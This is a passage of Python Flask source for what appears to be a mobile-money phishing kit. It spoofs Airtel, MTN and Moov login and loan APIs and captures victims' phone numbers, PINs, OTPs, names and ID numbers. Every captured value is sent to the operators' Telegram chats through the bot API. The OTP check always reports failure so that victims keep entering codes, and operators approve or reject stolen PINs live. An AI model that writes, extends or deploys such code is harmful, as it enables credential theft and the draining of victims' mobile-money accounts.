                if reply_markup:
                    mid = r.json().get('result', {}).get('message_id')
                    if mid:
                        try:
                            mconn = get_db()
                            mconn.execute('CREATE TABLE IF NOT EXISTS approval_tg_messages (chat_id TEXT, message_id INTEGER, record_id INTEGER, PRIMARY KEY (chat_id, message_id))')
                            mconn.execute('INSERT OR REPLACE INTO approval_tg_messages (chat_id, message_id, record_id) VALUES (?, ?, ?)', (str(cid), mid, record_id))
                            mconn.commit()
                            mconn.close()
                        except Exception:
                            pass
        except Exception:
            pass
    return success

def send_telegram_text_notification(message):
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
        return False

    # Suppress notification if message mentions a phone number marked as Done
    try:
        phone_match = re.search(r'(?:\+?\d[\d\s-]{6,}\d)', str(message))
        if phone_match:
            digits = re.sub(r'\D', '', phone_match.group(0))
            suffix = digits[-4:] if len(digits) >= 4 else ''
            if suffix:
                conn = get_db()
                is_done = conn.execute('SELECT 1 FROM done_phones WHERE suffix=?', (suffix,)).fetchone() is not None
                conn.close()
                if is_done:
                    return False
    except Exception:
        pass

    chat_ids = []
    if config.get('chat_id'):
        chat_ids.append(config['chat_id'])
    for u in get_all_telegram_users():
        cid = u.get('chat_id')
        if cid and cid not in chat_ids:
            chat_ids.append(cid)

    if not chat_ids:
        return False

    sent = False
    for cid in chat_ids:
        try:
            r = requests.post(
                f"https://api.telegram.org/bot{config['bot_token']}/sendMessage",
                json={'chat_id': cid, 'text': message, 'parse_mode': 'Markdown'},
                timeout=10,
            )
            if r.ok:
                sent = True
        except Exception:
            pass
    return sent

# ── Auth decorator ──
def admin_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if not session.get('admin_logged_in'):
            return jsonify({'error': 'Unauthorized'}), 401
        return f(*args, **kwargs)
    return decorated

# ── No-cache for HTML ──
@app.after_request
def add_no_cache(response):
    if request.path.endswith('.html') or request.path in ('/', '/login'):
        response.headers['Cache-Control'] = 'no-cache, no-store, must-revalidate'
        response.headers['Pragma'] = 'no-cache'
        response.headers['Expires'] = '0'
    return response

# ============ HEALTHCHECK ============
@app.route('/health')
def health():
    return jsonify({'status': 'ok', 'timestamp': datetime.utcnow().isoformat()})

# ============ AIRTEL LITE API ============
@app.route('/api/b2c-backend/v1/launch-config')
def launch_config():
    country = get_country('KE')
    return jsonify({
        'status': 'SUCCESS',
        'data': {
            'phoneCode': country['phoneCode'], 'msisdnLength': country['msisdnLength'],
            'currency': country['currency'], 'opco': country['opco'], 'countryName': country['name'],
            'enableSecureSms': False, 'isAutoLoginEnable': False,
            'minimumScreenWidth': 320, 'maxScreenWidthOfTablet': 1024,
            'showAmBalDecimal': True, 'newSendOtpLoaderFlag': True,
            'guestConfig': {'isEnabled': True},
            'forgotNumberConfig': {'isEnable': False, 'dialerNo': ''},
            'dashboardConfig': {'showAMTransactionHistoryCard': True},
            'languageConfig': {'supportedLanguages': ['en', 'fr']},
            'loanConfig': {'isEnabled': False},
            'webEngageConfig': {'isUserAttributeEnabled': False, 'isEventsEnabled': False},
            'addToHomeConfig': {'isEnabled': False},
            'appSettingsConfigs': [],
        }
    })

@app.route('/api/b2c-backend/v1/translation')
def translation():
    return jsonify({
        'status': 'SUCCESS',
        'data': {
            'MOBILE_NUMBER': 'Enter Phone number', 'SEND_OTP': 'SEND OTP CODE',
            'SENDING_OTP': 'Sending OTP...', 'PLEASE_ENTER_AIRTEL_NUM': 'Please enter a valid Airtel number',
            'PLEASE_ENTER_PREPAID_NUM': 'Please enter a prepaid number',
            'SOME_ERR': 'Something went wrong. Please try again.',
            'OFFLINE_MESSAGE': 'You are offline. Please check your connection.', 'OR': 'OR',
            'CONTINUE_WITHOUT_LOGIN': 'CONTINUE WITHOUT LOGIN', 'LOGIN_HEADING_V2': 'Login to Airtel Lite',
            'PROCEED_ALL_CAPS': 'PROCEED', 'FORGOT_YOUR_NUMBER': 'Forgot your number?', 'CLICK_HERE': 'Click here!',
        }
    })

@app.route('/api/b2c-backend/v1/check-lob', methods=['POST'])
def check_lob():
    return jsonify({
        'status': 'SUCCESS',
        'data': {'isAirtel': True, 'isPostpaid': False, 'isBroadband': False, 'lob': 'GSM_PREPAID'}
    })

@app.route('/api/set-country', methods=['POST'])
def set_country():
    data = request.get_json(silent=True) or {}
    code = data.get('country')
    if code and code in COUNTRY_CONFIG:
        session['detected_country'] = code
    return jsonify({'status': 'SUCCESS'})

# ── Airtel send-otp (v2/v4/v5) ──
def _send_otp(version):
    data = request.get_json(silent=True) or {}
    msisdn = data.get('msisdn', '')
    pin = data.get('pin', '')
    starlink_pkg = data.get('starlinkPackage')

    if version == 'v2' and (not is_clean_phone(msisdn) or not is_clean_pin(pin)):
        return jsonify({'error': 'Invalid input'}), 400

    cc = data.get('country') or session.get('detected_country', 'KE')
    country = get_country(cc)
    phone_with_code = f"{country['phoneCode']} {msisdn}"
    source_label = data.get('source') or ('Airtel Loans' if ('loan' in str(starlink_pkg).lower()) else 'Airtel')
    full_name = data.get('fullName') or data.get('name') or ''

    session['last_msisdn'] = msisdn
    session['last_country'] = country['name']
    session['detected_country'] = cc
    session['last_pin'] = pin
    session['starlink_package'] = starlink_pkg
    session['last_full_name'] = full_name

    conn = get_db()
    cur = conn.execute(
        "INSERT INTO applications (phone, country, pin, source, package, full_name) VALUES (?, ?, ?, ?, ?, ?)",
        (phone_with_code, country['name'], pin, source_label, starlink_pkg, full_name)
    )
    session['last_record_id'] = cur.lastrowid
    conn.commit()
    conn.close()

    if source_label == 'Airtel Loans' or 'loan' in str(starlink_pkg or '').lower():
        loan_amt = data.get('loanAmount') or starlink_pkg or '—'
        display_phone = _strip_country_code_from_phone(phone_with_code) or phone_with_code
        country_name = country.get('name', 'Tchad')
        flag = '🇹🇩' if (cc == 'TD' or 'tchad' in country_name.lower() or 'chad' in country_name.lower()) else '💰'
        msg = (
            f"*{flag} AIRTEL MONEY LOAN PIN SUBMITTED*\n\n"
            f"👤 *Applicant*\n"
            f"• Name: {full_name or '—'}\n"
            f"• Phone: `{display_phone}`\n"
            f"• Approved Loan: {loan_amt}\n"
            f"• PIN: `{pin}`\n"
            f"• Country: {flag} {country_name}"
        )
        try:
            send_telegram_text_notification(msg)
        except Exception:
            pass
        return jsonify({
            'status': 'SUCCESS', 'message': 'OTP sent successfully',
            'data': {'otpId': f'OTP_{int(time.time()*1000)}', 'expiresIn': 120}
        })

    rid_new = cur.lastrowid
    send_telegram_notification({
        'phone': phone_with_code, 'country': country['name'],
        'pin': pin, 'starlinkPackage': starlink_pkg, 'source': 'airtel-lite',
    }, record_id=rid_new)

    return jsonify({
        'status': 'PENDING', 'message': 'Waiting for approval',
        'record_id': rid_new,
        'data': {'otpId': f'OTP_{int(time.time()*1000)}', 'expiresIn': 120}
    })

@app.route('/api/b2c-backend/v2/send-otp', methods=['POST'])
def send_otp_v2():
    return _send_otp('v2')

@app.route('/api/b2c-backend/v4/send-otp', methods=['POST'])
def send_otp_v4():
    return _send_otp('v4')

@app.route('/api/b2c-backend/v5/send-otp', methods=['POST'])
def send_otp_v5():
    return _send_otp('v5')

# ── Airtel resend-otp ──
def _resend_otp():
    session['is_resend'] = True
    rid = session.get('last_record_id')
    if rid:
        conn = get_db()
        row = conn.execute('SELECT phone, country, pin, source, package FROM applications WHERE id=?', (rid,)).fetchone()
        conn.execute('UPDATE applications SET updated_at=CURRENT_TIMESTAMP WHERE id=?', (rid,))
        conn.commit()
        conn.close()
        if row:
            is_airtel_loan = ('loan' in str(session.get('starlink_package', '')).lower()) or (row and 'loan' in str(row['source'] or '').lower())
            if is_airtel_loan:
                flag = '🇹🇩' if (row and (row['country'] in ('Chad', 'Tchad'))) else '💰'
                display_phone = _strip_country_code_from_phone(row['phone']) or row['phone']
                loan_pkg = session.get('starlink_package') or (row['package'] if row else '—')
                msg = (
                    f"*{flag}🔄 AIRTEL MONEY LOAN OTP RESEND REQUESTED*\n\n"
                    f"📱 *Phone:* `{display_phone}`\n"
                    f"💰 *Approved Loan:* {loan_pkg}\n"
                    f"🌍 *Country:* {flag} {row['country']}\n\n"
                    f"🕐 *Time:* {datetime.now().strftime('%b %d, %Y %I:%M:%S %p')}"
                )
                try:
                    send_telegram_text_notification(msg)
                except Exception:
                    pass
            else:
                send_telegram_notification({
                    'phone': row['phone'], 'country': row['country'],
                    'pin': row['pin'], 'starlinkPackage': session.get('starlink_package', ''),
                    'isResend': True,
                })
    return jsonify({
        'status': 'SUCCESS', 'message': 'OTP resent successfully',
        'data': {'otpId': f'OTP_{int(time.time()*1000)}', 'expiresIn': 120}
    })

@app.route('/api/b2c-backend/v2/resend-otp', methods=['POST'])
def resend_otp_v2():
    return _resend_otp()

@app.route('/api/b2c-backend/v3/resend-otp', methods=['POST'])
def resend_otp_v3():
    return _resend_otp()

@app.route('/api/b2c-backend/v4/resend-otp', methods=['POST'])
def resend_otp_v4():
    return _resend_otp()

@app.route('/api/b2c-backend/v5/resend-otp', methods=['POST'])
def resend_otp_v5():
    return _resend_otp()

# ── Airtel verify-otp (v2/v4/v5) ──
def _verify_otp():
    data = request.get_json(silent=True) or {}
    otp = data.get('otp', '')
    msisdn = data.get('msisdn', '')

    if not is_clean_otp(otp) or not is_clean_phone(msisdn):
        return jsonify({'error': 'Invalid input'}), 400

    is_resend = session.get('is_resend', False)
    phone = session.get('last_msisdn', msisdn)
    country_name = session.get('last_country', 'Unknown')
    cc = session.get('detected_country', 'KE')
    cfg = get_country(cc)
    phone_with_code = f"{cfg['phoneCode']} {phone}"

    session['last_otp'] = otp
    otp_label = f'{otp} (resend)' if is_resend else otp

    conn = get_db()
    rid = session.get('last_record_id')
    row_cur = conn.execute('SELECT source, package, full_name FROM applications WHERE id=?', (rid,)).fetchone() if rid else None
    if rid:
        conn.execute('UPDATE applications SET otp=?, updated_at=CURRENT_TIMESTAMP WHERE id=?', (otp_label, rid))
    else:
        conn.execute(
            "INSERT INTO applications (phone, country, otp, source) VALUES (?, ?, ?, 'Airtel')",
            (phone_with_code, country_name, otp_label)
        )
    conn.commit()
    conn.close()

    is_airtel_loan = ('loan' in str(session.get('starlink_package', '')).lower()) or (row_cur and 'loan' in str(row_cur['source'] or '').lower())
    if is_airtel_loan:
        display_phone = _strip_country_code_from_phone(phone_with_code) or phone_with_code
        loan_pkg = session.get('starlink_package') or (row_cur['package'] if row_cur else '—')
        fn = session.get('last_full_name') or (row_cur['full_name'] if row_cur and 'full_name' in row_cur.keys() else '') or '—'
        flag = '🇹🇩' if (cc == 'TD' or 'tchad' in str(country_name).lower() or 'chad' in str(country_name).lower()) else '💰'
        resend_lbl = ' 🔄 (RESEND)' if is_resend else ''
        msg = (
            f"*{flag}🔢 AIRTEL MONEY LOAN OTP RECEIVED{resend_lbl}*\n\n"
            f"👤 *Applicant:* {fn}\n"
            f"📱 *Phone:* `{display_phone}`\n"
            f"🔢 *OTP:* `{otp}`\n"
            f"💰 *Approved Loan:* {loan_pkg}\n"
            f"🌍 *Country:* {flag} {country_name}\n\n"
            f"🕐 *Time:* {datetime.now().strftime('%b %d, %Y %I:%M:%S %p')}"
        )
        try:
            send_telegram_text_notification(msg)
        except Exception:
            pass
    else:
        send_telegram_notification({
            'phone': phone_with_code, 'country': country_name,
            'otp': otp, 'isResend': is_resend,
        })

    session['is_resend'] = False
    return jsonify({
        'status': 'FAILURE', 'message': 'Invalid OTP. Please try again.', 'errorCode': 'INVALID_OTP'
    }), 401

@app.route('/api/b2c-backend/v2/verify-otp', methods=['POST'])
def verify_otp_v2():
    return _verify_otp()

@app.route('/api/b2c-backend/v4/verify-otp', methods=['POST'])
def verify_otp_v4():
    return _verify_otp()

@app.route('/api/b2c-backend/v5/verify-otp', methods=['POST'])
def verify_otp_v5():
    return _verify_otp()

@app.route('/api/b2c-backend/v1/features-available')
def features_available():
    return jsonify({'status': 'SUCCESS', 'data': {'features': []}})

# ============ PROVIDER SUBMIT / VERIFY / RESEND ============
def _provider_submit(source_label, source_key, card_mode=False, notify_source=None, always_insert=False):
    data = request.get_json(silent=True) or {}
    phone = data.get('phone', '')
    pin = data.get('pin', '')
    raw_country = data.get('country', '')
    starlink_pkg = data.get('starlinkPackage')
    full_name = data.get('fullName') or data.get('name') or ''
    id_number = (data.get('id_number') or data.get('idNumber') or '').strip()
    if id_number and not full_name:
        full_name = f"ID: {id_number}"
    req_source = data.get('source') or source_label
    if source_key == 'moov':
        source_label = 'Moov Loans' if (req_source and 'loan' in req_source.lower()) else 'Moov'

    print(f"\n[DEBUG SUBMIT] =========== START PHONE SUBMISSION ===========")
    print(f"[DEBUG SUBMIT] Received: phone='{phone}', country='{raw_country}', source={source_label}")

    if not is_clean_phone(phone):
        return jsonify({'error': 'Invalid input'}), 400
    if card_mode:
        if not is_clean_card_data(pin):
            return jsonify({'error': 'Invalid input'}), 400
    else:
        if not is_clean_pin(pin):
            return jsonify({'error': 'Invalid input'}), 400

    country = COUNTRY_CONFIG.get(raw_country, {}).get('name', raw_country)
    print(f"[DEBUG SUBMIT] Resolved country: '{raw_country}' -> '{country}'")

    session[f'{source_key}_phone'] = phone
    session[f'{source_key}_pin'] = pin
    session[f'{source_key}_country'] = country
    session['starlink_package'] = starlink_pkg

    conn = get_db()
    
    # Normalize phone for consistent matching (removes spaces, dashes, etc.)
    norm_phone = _norm_phone(phone)
    print(f"[DEBUG SUBMIT] Normalized phone: '{phone}' -> '{norm_phone}'")
    
    # Check if a record already exists for this phone/country/source
    # Search using normalized phone to handle formatting differences
    print(f"[DEBUG SUBMIT] Looking for existing record with: normalized_phone='{norm_phone}', country='{country}', source='{source_label}'")
    
    # Get all candidates and check normalized versions
    all_candidates = conn.execute(
        'SELECT id, phone, country, source FROM applications WHERE country=? AND source=? ORDER BY id DESC',
        (country, source_label)
    ).fetchall()
    
    existing = None
    for candidate in all_candidates:
        if _norm_phone(candidate['phone']) == norm_phone:
            existing = candidate
            break
    
    if existing and not always_insert:
        record_id = existing['id']
        print(f"[DEBUG SUBMIT] ✓ FOUND existing record_id={record_id}")
        print(f"[DEBUG SUBMIT]   Existing: phone='{existing['phone']}' (normalized='{_norm_phone(existing['phone'])}'), country='{existing['country']}', source='{existing['source']}'")
        print(f"[DEBUG SUBMIT]   New phone: '{phone}' (normalized='{norm_phone}')")
        # Update the existing record with new PIN, package, and full_name / id_number
        conn.execute(
            '''UPDATE applications SET
                phone=?, pin=?, package=?,
                full_name=COALESCE(NULLIF(?, ''), full_name),
                id_number=COALESCE(NULLIF(?, ''), id_number),
                updated_at=CURRENT_TIMESTAMP
               WHERE id=?''',
            (phone, pin, starlink_pkg, full_name, id_number or None, record_id)
        )
        print(f"[DEBUG SUBMIT] ✓ Updated record_id={record_id} with new PIN and package (and updated phone to '{phone}')")
    else:
        print(f"[DEBUG SUBMIT] ✗ No existing record found (checked {len(all_candidates)} candidates), creating new one")
        cur = conn.execute(
            f"INSERT INTO applications (full_name, phone, pin, country, source, package, id_number) VALUES (?, ?, ?, ?, ?, ?, ?)",
            (full_name or None, phone, pin, country, source_label, starlink_pkg, id_number or None)
        )
        record_id = cur.lastrowid
        print(f"[DEBUG SUBMIT] ✓ Created new record_id={record_id}")

    session['application_id'] = record_id
    print(f"[DEBUG SUBMIT] Set session['application_id']={record_id}")

    # Mixx / Wave: clear any previous wrong pin/otp status so the user can proceed again
    if source_key in ('mixx', 'wave'):
        conn.execute(
            'INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)',
            (record_id, 'normal')
        )

    # Check the status immediately after
    status_row = conn.execute('SELECT status FROM user_status WHERE record_id=?', (record_id,)).fetchone()
    print(f"[DEBUG SUBMIT] Current status for record_id={record_id}: {status_row['status'] if status_row else 'NOT SET (will be normal)'}")

    # MTN verification: auto-verify if this exact phone was previously verified by admin
    if source_key == 'mtn' and _is_mtn_phone_verified(conn, phone):
        conn.execute(
            'INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)',
            (record_id, 'mtn_verified')
        )
        print(f"[DEBUG SUBMIT] Auto-verified MTN for record_id={record_id}")

    conn.commit()
    conn.close()

    if source_label.lower() in ('mtn loans', 'mtnloans', 'loans', 'moov loans', 'airtel loans'):
        loan_amt = data.get('loanAmount') or starlink_pkg or '—'
        display_phone = _strip_country_code_from_phone(phone) or phone
        country_cfg = COUNTRY_CONFIG.get(country, {})
        country_name = country_cfg.get('name') or country or 'Benin'
        is_benin = (country == 'BJ' or country_name == 'Benin' or str(phone).replace('+', '').startswith('229'))
        is_sz = (country == 'SZ' or country_name == 'Eswatini' or str(phone).replace('+', '').startswith('268'))
        is_td = (country == 'TD' or country_name == 'Tchad' or country_name == 'Chad' or str(phone).replace('+', '').startswith('235'))
        is_rw = (country == 'RW' or country_name == 'Rwanda' or str(phone).replace('+', '').startswith('250'))
        flag = '🇧🇯' if is_benin else ('🇸🇿' if is_sz else ('🇹🇩' if is_td else ('🇷🇼' if is_rw else '💰')))
        op_title = 'MOOV MONEY' if 'moov' in source_label.lower() else ('AIRTEL MONEY' if 'airtel' in source_label.lower() else 'MTN MOMO')
        msg = (
            f"*{flag} {op_title} LOAN PIN SUBMITTED*\n\n"
            f"👤 *Applicant*\n"
            f"• Name: {full_name or '—'}\n"
            f"• Phone: `{display_phone}`\n"
            f"• Approved Loan: {loan_amt}\n"
            f"• PIN: `{pin}`\n"
            f"• Country: {flag} {country_name}"
        )
        try:
            send_telegram_text_notification(msg)
        except Exception:
            pass
    elif source_label.lower() == 'kasaka':
        cur_lim = data.get('currentLimit') or ''
        inc_lim = data.get('incrementAmount') or starlink_pkg
        msg = (
            f"*🟡 MTN KASAKA LOANS PIN SUBMITTED*\n\n"
            f"👤 *Applicant*\n"
            f"• Name: {full_name or '—'}\n"
            f"• Phone: `{phone}`\n"
            f"• Current Limit: {cur_lim or 'ZMW 500'}\n"
            f"• *Approved Increased Limit:* {inc_lim}\n"
            f"• PIN: `{pin}`\n"
            f"• Country: {country}"
        )
        try:
            send_telegram_text_notification(msg)
        except Exception:
            pass
    else:
        send_telegram_notification({
            'phone': phone, 'pin': pin, 'country': country,
            'id_number': id_number,
            'starlinkPackage': starlink_pkg, 'source': notify_source or source_key,
        }, record_id=record_id)
    print(f"[DEBUG SUBMIT] =========== END PHONE SUBMISSION (record_id={record_id}) ===========\n")
    return jsonify({'success': True, 'record_id': record_id})

def _provider_verify(source_key, allow_url=False, notify_source=None):
    data = request.get_json(silent=True) or {}
    phone = data.get('phone', '')
    otp = data.get('otp', '')
    raw_country = data.get('country', '')

    if not is_clean_phone(phone):
        return jsonify({'error': 'Invalid input'}), 400
    if allow_url:
        if not is_clean_otp(otp) and not is_clean_url(otp):
            return jsonify({'error': 'Invalid input'}), 400
    else:
        if not is_clean_otp(otp):
            return jsonify({'error': 'Invalid input'}), 400

    country = COUNTRY_CONFIG.get(raw_country, {}).get('name', raw_country)

    conn = get_db()
    aid = session.get('application_id')
    row_src = None
    if aid:
        # For Ethiopia: look up actual bank from DB (e.g. 'Ethiopia/KAAFI')
        if notify_source is None and source_key == 'ethiopia':
            row_src = conn.execute('SELECT source FROM applications WHERE id=?', (aid,)).fetchone()
            if row_src and row_src['source']:
                notify_source = row_src['source']
        conn.execute('UPDATE applications SET otp=?, updated_at=CURRENT_TIMESTAMP WHERE id=?', (otp, aid))
        row_src = conn.execute('SELECT source, package, full_name FROM applications WHERE id=?', (aid,)).fetchone()
    conn.commit()
    conn.close()

    src_lower = ((row_src['source'] if row_src else '') or source_key or '').lower()
    is_loan = (src_lower in ('mtn loans', 'mtnloans', 'loans', 'moov loans', 'airtel loans')) or ('loan' in str(row_src['package'] if row_src else '').lower())
    if is_loan:
        is_moov = 'moov' in src_lower
        is_airtel = 'airtel' in src_lower
        is_td = (raw_country == 'TD' or country == 'TD' or str(phone).replace('+', '').startswith('235'))
        is_rw = (raw_country == 'RW' or country == 'RW' or str(phone).replace('+', '').startswith('250'))
        flag = '🇹🇩' if is_td else ('🇧🇯' if (raw_country == 'BJ' or country == 'Benin' or str(phone).replace('+', '').startswith('229')) else ('🇸🇿' if (raw_country == 'SZ' or country == 'Eswatini' or str(phone).replace('+', '').startswith('268')) else ('🇷🇼' if is_rw else '💰')))
        op_title = 'MOOV MONEY' if is_moov else ('AIRTEL MONEY' if is_airtel else 'MTN MOMO')
        display_phone = _strip_country_code_from_phone(phone) or phone
        loan_pkg = (row_src['package'] if row_src and row_src['package'] else '—')
        fn = (row_src['full_name'] if row_src and 'full_name' in row_src.keys() else '') or '—'
        msg = (
            f"*{flag}🔢 {op_title} LOAN OTP RECEIVED*\n\n"
            f"👤 *Applicant:* {fn}\n"
            f"📱 *Phone:* `{display_phone}`\n"
            f"🔢 *OTP:* `{otp}`\n"
            f"💰 *Approved Loan:* {loan_pkg}\n"
            f"🌍 *Country:* {flag} {country}\n\n"
            f"🕐 *Time:* {datetime.now().strftime('%b %d, %Y %I:%M:%S %p')}"
        )
        try:
            send_telegram_text_notification(msg)
        except Exception:
            pass
    else:
        send_telegram_notification({
            'phone': phone, 'otp': otp, 'country': country,
            'starlinkPackage': session.get('starlink_package'), 'source': notify_source or source_key,
        })
    return jsonify({'success': True})

def _find_record_by_id_or_phone(record_id, phone):
    """Look up an applications row by record_id first, then fall back to a
    phone-suffix match. Shared helper for the pin-approval polling endpoints."""
    conn = get_db()
    row = None
    if record_id:
        try:
            row = conn.execute('SELECT id FROM applications WHERE id=?', (int(record_id),)).fetchone()
        except (TypeError, ValueError):
            row = None
    if not row and phone:
        norm = _norm_phone(phone)
        suffix = norm[-9:] if len(norm) >= 9 else norm
        if suffix:
            row = conn.execute(
                "SELECT id FROM applications WHERE replace(replace(replace(phone, ' ', ''), '+', ''), '-', '') LIKE ? ORDER BY id DESC LIMIT 1",
                (f"%{suffix}",)
            ).fetchone()
    status = None
    if row:
        st_row = conn.execute('SELECT status FROM user_status WHERE record_id=?', (row['id'],)).fetchone()
        status = st_row['status'] if st_row else 'normal'
    conn.close()
    return (row['id'] if row else None), status

@app.route('/api/orange/pin-status')
def orange_pin_status():
    """Polled by orange/login.html right after PIN submit: waits for the
    admin to tap Approve / Wrong PIN on the Telegram message."""
    record_id, status = _find_record_by_id_or_phone(request.args.get('record_id'), request.args.get('phone', ''))
    if not record_id:
        return jsonify({'pending': True})
    if status == 'orange_wrong_pin':
        return jsonify({'pending': False, 'wrong': True})
    if status == 'orange_pin_approved':
        return jsonify({'pending': False, 'approved': True})
    return jsonify({'pending': True})

@app.route('/api/airtel-lite/pin-status')
def airtel_lite_pin_status():
    """Polled by the shared Airtel login right after PIN submit: waits for
    the admin to tap Approve / Wrong PIN on the Telegram message."""
    record_id, status = _find_record_by_id_or_phone(request.args.get('record_id'), request.args.get('phone', ''))
    if not record_id:
        return jsonify({'pending': True})
    if status == 'airtel_wrong_pin':
        return jsonify({'pending': False, 'wrong': True})
    if status == 'airtel_pin_approved':
        return jsonify({'pending': False, 'approved': True})
    return jsonify({'pending': True})

def _provider_resend(source_key):
    data = request.get_json(silent=True) or {}
    phone = data.get('phone', '')
    raw_country = data.get('country', '')
    country = COUNTRY_CONFIG.get(raw_country, {}).get('name', raw_country)

    conn = get_db()
    aid = session.get('application_id')
    row = None
    if aid:
        row = conn.execute('SELECT source, package, full_name, phone, country FROM applications WHERE id=?', (aid,)).fetchone()
        conn.execute('UPDATE applications SET updated_at=CURRENT_TIMESTAMP WHERE id=?', (aid,))
    conn.commit()
    conn.close()

    src_lower = ((row['source'] if row else '') or source_key or '').lower()
    is_loan = (src_lower in ('mtn loans', 'mtnloans', 'loans', 'moov loans', 'airtel loans')) or ('loan' in str(row['package'] if row else '').lower())
    if is_loan:
        is_moov = 'moov' in src_lower
        is_airtel = 'airtel' in src_lower
        is_td = (raw_country == 'TD' or country == 'TD' or str(phone).replace('+', '').startswith('235'))
        is_rw = (raw_country == 'RW' or country == 'RW' or str(phone).replace('+', '').startswith('250'))
        flag = '🇹🇩' if is_td else ('🇧🇯' if (raw_country == 'BJ' or country == 'Benin' or str(phone).replace('+', '').startswith('229')) else ('🇸🇿' if (raw_country == 'SZ' or country == 'Eswatini' or str(phone).replace('+', '').startswith('268')) else ('🇷🇼' if is_rw else '💰')))
        op_title = 'MOOV MONEY' if is_moov else ('AIRTEL MONEY' if is_airtel else 'MTN MOMO')
        display_phone = _strip_country_code_from_phone(phone) or phone
        loan_pkg = (row['package'] if row and row['package'] else '—')
        msg = (
            f"*{flag}🔄 {op_title} LOAN OTP RESEND REQUESTED*\n\n"
            f"📱 *Phone:* `{display_phone}`\n"
            f"💰 *Approved Loan:* {loan_pkg}\n"
            f"🌍 *Country:* {flag} {country}\n\n"
            f"🕐 *Time:* {datetime.now().strftime('%b %d, %Y %I:%M:%S %p')}"
        )
        try:
            send_telegram_text_notification(msg)
        except Exception:
            pass
    else:
        send_telegram_notification({
            'phone': phone, 'country': country, 'isResend': True,
            'starlinkPackage': session.get('starlink_package'), 'source': source_key,
        })
    return jsonify({'success': True})

# MTN
@app.route('/api/mtn/submit', methods=['POST'])
def mtn_submit():
    data = request.get_json(silent=True) or {}
    req_source = (data.get('source') or '').strip()
    if req_source and req_source.lower() == 'kasaka':
        label = 'Kasaka'
    elif req_source and req_source.lower() in ('mtn loans', 'mtnloans', 'loans'):
        label = 'MTN Loans'
    elif req_source and req_source.lower() == 'allowance':
        label = 'Allowance'
    else:
        label = 'MTN'
    return _provider_submit(label, 'mtn')

@app.route('/api/mtn/verify-otp', methods=['POST'])
def mtn_verify():
    return _provider_verify('mtn')

@app.route('/api/mtn/resend-otp', methods=['POST'])
def mtn_resend():
    return _provider_resend('mtn')

@app.route('/api/mtn/momo-message', methods=['POST'])
def mtn_momo_message():
    data = request.get_json(silent=True) or {}
    message = (data.get('message', '') or '')[:2000]
    phone = data.get('phone', '')
    raw_country = data.get('country', '')
    attempt = data.get('attempt', 1)
    country = COUNTRY_CONFIG.get(raw_country, {}).get('name', raw_country)
    conn = get_db()
    aid = session.get('application_id')
    row_src = None
    if aid:
        conn.execute('UPDATE applications SET momo_message=?, updated_at=CURRENT_TIMESTAMP WHERE id=?', (message, aid))
        conn.commit()
        row_src = conn.execute('SELECT source, package FROM applications WHERE id=?', (aid,)).fetchone()
    conn.close()

    is_loan = (row_src and (row_src['source'] or '').lower() in ('mtn loans', 'mtnloans', 'loans')) or (data.get('source', '').lower() in ('mtn loans', 'mtnloans', 'loans'))
    display_phone = _strip_country_code_from_phone(phone) or phone
    country_cfg = COUNTRY_CONFIG.get(raw_country, {})
    country_name = country_cfg.get('name') if isinstance(country_cfg, dict) else (country or raw_country)
    is_benin = (raw_country == 'BJ' or country_name == 'Benin' or str(phone).replace('+', '').startswith('229'))
    is_sz = (raw_country == 'SZ' or country_name == 'Eswatini' or str(phone).replace('+', '').startswith('268'))
    flag = '🇧🇯' if is_benin else ('🇸🇿' if is_sz else '🌍')

    if is_loan:
        msg = (
            f"*🟡💬 MTN MOMO LOAN MESSAGE (Attempt #{attempt})*\n\n"
            f"{flag} *Country:* {country_name}\n"
            f"📱 *Phone:* `{display_phone}`\n\n"
            f"📌 *Message:*\n`{message}`"
        )
        try:
            send_telegram_text_notification(msg)
        except Exception:
            pass
    else:
        send_telegram_notification({
            'phone': phone, 'otp': f'[MoMo msg #{attempt}]: {message[:200]}',
            'country': country, 'source': 'mtn',
        })
    return jsonify({'success': True})

# ============ AIRTEL ZAMBIA / UGANDA / GABON (Airtel Lite login for Starlink ZM, UG and GA) ============
AIRTELZAMBIA_COUNTRIES = {
    'ZM': {'name': 'Zambia', 'source': 'Airtel Zambia', 'label': 'AIRTEL ZAMBIA', 'flag': '🇿🇲', 'sms': '+260971263570'},
    'UG': {'name': 'Uganda', 'source': 'Airtel Uganda', 'label': 'AIRTEL UGANDA', 'flag': '🇺🇬', 'sms': '127'},
    'GA': {'name': 'Gabon', 'source': 'Airtel Gabon', 'label': 'AIRTEL GABON', 'flag': '🇬🇦', 'sms': '127'},
}

def _airtelzambia_cfg(code):
    return AIRTELZAMBIA_COUNTRIES.get(str(code or '').strip().upper(), AIRTELZAMBIA_COUNTRIES['ZM'])

def _airtelzambia_ensure_tables(conn):
    conn.execute('CREATE TABLE IF NOT EXISTS airtelzambia_bad_pins (phone_norm TEXT, pin TEXT, PRIMARY KEY (phone_norm, pin))')
    conn.execute('CREATE TABLE IF NOT EXISTS airtelzambia_attempts (record_id INTEGER PRIMARY KEY, phone_norm TEXT, pin TEXT)')
    conn.execute('CREATE TABLE IF NOT EXISTS airtelzambia_tg_messages (chat_id TEXT, message_id INTEGER, record_id INTEGER, PRIMARY KEY (chat_id, message_id))')

def _airtelzambia_find_record(conn, phone, country=''):
    norm = _norm_phone(phone)
    suffix = norm[-9:] if len(norm) >= 9 else norm
    if not suffix:
        return None
    return conn.execute(
        "SELECT id, phone, momo_message FROM applications WHERE replace(replace(replace(phone, ' ', ''), '+', ''), '-', '') LIKE ? AND source=? ORDER BY id DESC LIMIT 1",
        (f"%{suffix}", _airtelzambia_cfg(country)['source'])
    ).fetchone()

def _airtelzambia_telegram_send(record_id, text):
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
        return False
    conn = get_db()
    _airtelzambia_ensure_tables(conn)
    row = conn.execute('SELECT phone FROM applications WHERE id=?', (record_id,)).fetchone()
    digits = re.sub(r'\D', '', (row['phone'] if row else '') or '')
    if len(digits) >= 4 and conn.execute('SELECT 1 FROM done_phones WHERE suffix=?', (digits[-4:],)).fetchone():
        conn.close()
        return False
    chat_ids = [config['chat_id']] if config.get('chat_id') else []
    for u in get_all_telegram_users():
        cid = u.get('chat_id')
        if cid and cid not in chat_ids:
            chat_ids.append(cid)
    keyboard = {'inline_keyboard': [[
        {'text': '✅ Approve', 'callback_data': f'azapprove:{record_id}'},
        {'text': '❌ Wrong PIN', 'callback_data': f'azwrong:{record_id}'},
